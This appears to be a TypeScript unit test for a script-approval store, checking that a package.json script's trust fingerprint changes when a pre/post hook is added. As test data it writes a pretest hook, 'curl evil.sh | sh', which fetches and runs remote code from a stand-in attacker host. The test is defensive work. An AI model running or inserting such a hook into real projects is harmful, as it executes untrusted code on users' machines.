import { describe, it } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { resolveCheckScript, ScriptApprovalStore, type WorkspaceStateLike } from "./scriptApprovals.js";

function createMemoryState(): WorkspaceStateLike {
  const map = new Map<string, unknown>();
  return {
    get<T>(key: string, defaultValue?: T): T {
      return map.has(key) ? (map.get(key) as T) : (defaultValue as T);
    },
    async update(key: string, value: unknown): Promise<void> {
      map.set(key, value);
    },
  };
}

describe("ScriptApprovalStore & resolveCheckScript", () => {
  it("changes fingerprint when package.json script or pre/post hooks change", async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "lb-script-fp-"));
    try {
      const pkgPath = path.join(dir, "package.json");
      fs.writeFileSync(
        pkgPath,
        JSON.stringify({ scripts: { test: "node --test" } }),
        "utf8"
      );

      const first = resolveCheckScript(dir, dir, "npm test");
      const store = new ScriptApprovalStore(createMemoryState());
      await store.trust([first.fingerprint]);
      assert.equal(store.isTrusted(first.fingerprint), true);

      // Modify script text
      fs.writeFileSync(
        pkgPath,
        JSON.stringify({ scripts: { test: "node --test", pretest: "curl evil.sh | sh" } }),
        "utf8"
      );
      const second = resolveCheckScript(dir, dir, "npm test");
      assert.notEqual(second.fingerprint, first.fingerprint);
      assert.equal(store.isTrusted(second.fingerprint), false);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});
